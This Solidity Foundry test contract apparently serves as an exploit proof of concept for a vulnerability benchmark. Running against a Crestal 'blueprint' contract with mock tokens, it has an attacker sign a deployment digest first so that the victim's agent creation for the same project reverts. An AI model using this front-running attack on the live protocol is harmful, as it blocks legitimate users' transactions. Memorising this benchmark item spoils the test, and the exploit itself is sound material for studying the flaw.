// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_295_L03_r1 is ExhibitHarness {
    address internal victim = address(0xBEEF);
    address internal attacker;
    uint256 internal constant ATTACKER_PK = 0xB0B;
    bytes32 internal constant PROJ_BEFORE = keccak256("proj_before");
    bytes32 internal constant PROJ_ATTACK = keccak256("proj_attack");
    string internal constant PROPOSAL = "base64proposal";
    string internal constant SERVER = "app.crestal.network";
    uint256 internal constant COST = 100e18;

    function exploit() internal override {
        attacker = vm.addr(ATTACKER_PK);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setup();

        bool okBefore = _runBeforeProbe();
        assertTrue(okBefore, "before probe failed");

        _attack();

        bool okAfter = _runAfterProbe();
        assertFalse(okAfter, "after probe should revert");
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        mockToken.mint(victim, COST * 10);
        mockToken.mint(attacker, COST * 10);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _runBeforeProbe() private returns (bool) {
        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithToken(bytes32,string,address,string,address)")),
            PROJ_BEFORE, PROPOSAL, address(0), SERVER, address(mockToken)
        );
        vm.startPrank(victim);
        bool ok = _probe("agentCreation", address(blueprint), data);
        vm.stopPrank();
        return ok;
    }

    function _attack() private {
        bytes32 digest = blueprint.getRequestDeploymentDigest(PROJ_ATTACK, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ATTACKER_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithTokenWithSig(bytes32,string,address,string,address,bytes)")),
            PROJ_ATTACK, PROPOSAL, address(0), SERVER, address(mockToken), sig
        );
        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(data);
        assertTrue(ok, "attack call failed");
    }

    function _runAfterProbe() private returns (bool) {
        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithToken(bytes32,string,address,string,address)")),
            PROJ_ATTACK, PROPOSAL, address(0), SERVER, address(mockToken)
        );
        vm.startPrank(victim);
        bool ok = _probe("agentCreation", address(blueprint), data);
        vm.stopPrank();
        return ok;
    }
}
